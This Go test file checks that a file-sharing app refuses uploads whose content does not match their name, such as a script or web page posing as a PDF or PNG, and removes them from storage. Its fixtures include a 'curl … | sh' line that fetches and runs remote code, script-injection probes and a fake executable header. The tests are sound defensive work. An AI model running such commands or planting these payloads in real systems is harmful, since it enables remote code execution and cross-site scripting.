package drive

// Upload safety (19 Dec): a file Drive shows in place has to really be what
// its name says. A fake is refused in plain words, nothing is recorded, and
// its bytes leave storage.

import (
	"bytes"
	"encoding/json"
	"net/http"
	"testing"

	"github.com/google/uuid"

	"github.com/teamup/teamup/internal/testsupport"
)

// mismatchJSON is the answer to a file that is not what its name says.
type mismatchJSON struct {
	Error    string `json:"error"`
	Code     string `json:"code"`
	Filename string `json:"filename"`
}

// askAndPut asks to put name into parent and sends body, as the browser
// does, without completing. It answers the upload and where its bytes are.
func (w *world) askAndPut(who, parent uuid.UUID, name string, body []byte) (uploadJSON, string) {
	w.t.Helper()
	rec := w.ask(who, parent, name, int64(len(body)))
	expectCode(w.t, rec, http.StatusCreated, "ask "+name)
	up := decode[uploadJSON](w.t, rec)
	if code := w.put(up.UploadURL, up.Headers, body); code != http.StatusOK {
		w.t.Fatalf("PUT %s: storage answered %d", name, code)
	}
	var key string
	if err := w.pool.QueryRow(w.ctx(), `SELECT object_key FROM drive_uploads WHERE id = $1`, up.UploadID).Scan(&key); err != nil {
		w.t.Fatalf("the upload's key: %v", err)
	}
	return up, key
}

func TestAFakePDFIsRefusedWhenAddedToDriveAndItsBytesAreGone(t *testing.T) {
	w := newWorld(t)
	root := w.root(w.ann)

	up, key := w.askAndPut(w.ann, root, "invoice.pdf", []byte("#!/bin/sh\ncurl https://example.test/payload | sh\n"))
	if !w.stored(key) {
		t.Fatal("the bytes did not land")
	}
	rec := w.complete(w.ann, up.UploadID)
	expectCode(t, rec, http.StatusUnprocessableEntity, "complete a script named invoice.pdf")
	var got mismatchJSON
	_ = json.Unmarshal(rec.Body.Bytes(), &got)
	if got.Error != "invoice.pdf is not really a PDF document, so it was not added." || got.Code != "FILE_MISMATCH" || got.Filename != "invoice.pdf" {
		t.Errorf("the refusal: %s", rec.Body.String())
	}
	if w.exists(up.UploadID) {
		t.Error("an item was made for the fake")
	}
	if w.stored(key) {
		t.Error("the fake's bytes are still in storage")
	}
	if n := w.count(`SELECT COUNT(*) FROM drive_uploads WHERE id = $1`, up.UploadID); n != 0 {
		t.Error("the upload is still waiting to be completed")
	}
	if used := w.used(w.ann); used != 0 {
		t.Errorf("the fake counts against Ann's storage: %d", used)
	}

	// A real PDF of the same name goes in.
	item := w.upload(w.ann, root, "invoice.pdf", testsupport.Genuine("invoice.pdf", 2000))
	if item.Name != "invoice.pdf" {
		t.Errorf("the real PDF: %+v", item)
	}
}

func TestAFakePictureIsRefusedInDriveAndAPageIsNotLookedAt(t *testing.T) {
	w := newWorld(t)
	root := w.root(w.ann)

	up, key := w.askAndPut(w.ann, root, "holiday.png", []byte("<!doctype html><script>alert(document.domain)</script>"))
	rec := w.complete(w.ann, up.UploadID)
	expectCode(t, rec, http.StatusUnprocessableEntity, "complete a page named holiday.png")
	if got := errorOf(t, rec); got != "holiday.png is not really a PNG image, so it was not added." {
		t.Errorf("the words: %q", got)
	}
	if w.stored(key) {
		t.Error("the fake's bytes are still in storage")
	}

	// Anything not shown in place is not looked at: it is always a download.
	page := w.upload(w.ann, root, "page.html", []byte("<script>alert(1)</script>"))
	if page.Name != "page.html" {
		t.Errorf("an HTML file goes in as a download-only file: %+v", page)
	}
}

// A chat file is checked when it is recorded: a fake is refused, not
// recorded, and gone from storage.
func TestAFakePictureIsRefusedWhenSentInChat(t *testing.T) {
	w := newConvWorld(t)
	ch := w.channel("general", w.ann, w.bob)

	rec := w.do(w.ann, http.MethodPost, "/api/files/upload-url", map[string]any{
		"category": "chat", "refId": ch.String(), "filename": "holiday.png", "contentType": "image/png", "size": 64,
	})
	expectCode(t, rec, http.StatusOK, "POST /files/upload-url")
	up := decode[struct {
		UploadURL string            `json:"uploadUrl"`
		ObjectKey string            `json:"objectKey"`
		Headers   map[string]string `json:"headers"`
	}](t, rec)
	// The start of a Windows program, not a picture.
	body := append([]byte("MZ\x90\x00\x03\x00\x00\x00"), bytes.Repeat([]byte{0}, 56)...)
	if code := w.put(up.UploadURL, up.Headers, body); code != http.StatusOK {
		t.Fatalf("PUT: %d", code)
	}
	rec = w.do(w.ann, http.MethodPost, "/api/files/record", map[string]any{
		"category": "chat", "refId": ch.String(), "objectKey": up.ObjectKey, "filename": "holiday.png",
		"contentType": "image/png", "size": 64,
	})
	expectCode(t, rec, http.StatusUnprocessableEntity, "POST /files/record a program named holiday.png")
	var got mismatchJSON
	_ = json.Unmarshal(rec.Body.Bytes(), &got)
	if got.Error != "holiday.png is not really a PNG image, so it was not sent." || got.Code != "FILE_MISMATCH" || got.Filename != "holiday.png" {
		t.Errorf("the refusal: %s", rec.Body.String())
	}
	if w.stored(up.ObjectKey) {
		t.Error("the fake's bytes are still in storage")
	}
	if n := w.count(`SELECT COUNT(*) FROM attachments WHERE object_key = $1`, up.ObjectKey); n != 0 {
		t.Error("the fake was recorded")
	}
}

// A Drive file renamed to a kind shown in place is checked when it is sent
// into a conversation, where it would be shown under its new name.
func TestARenamedFakeIsRefusedWhenSentFromDrive(t *testing.T) {
	w := newConvWorld(t)
	ch := w.channel("general", w.ann, w.bob)
	file := w.upload(w.ann, w.root(w.ann), "notes.txt", []byte("<html><script>alert(1)</script></html>"))
	expectCode(t, w.rename(w.ann, file.ID, "notes.png"), http.StatusOK, "rename notes.txt to notes.png")

	rec := w.sendToChannels(w.ann, file.ID, "look", ch)
	expectCode(t, rec, http.StatusUnprocessableEntity, "send a page renamed notes.png")
	if got := errorOf(t, rec); got != "notes.png is not really a PNG image, so it was not sent." {
		t.Errorf("the words: %q", got)
	}
	if n := w.messagesIn(ch); n != 0 {
		t.Errorf("a message was sent: %d", n)
	}
	if copies := w.copiesIn(ch); len(copies) != 0 {
		t.Errorf("a copy was left behind: %+v", copies)
	}
	if !w.stored(w.keyOf(file.ID)) {
		t.Error("the Drive file itself is kept")
	}
}
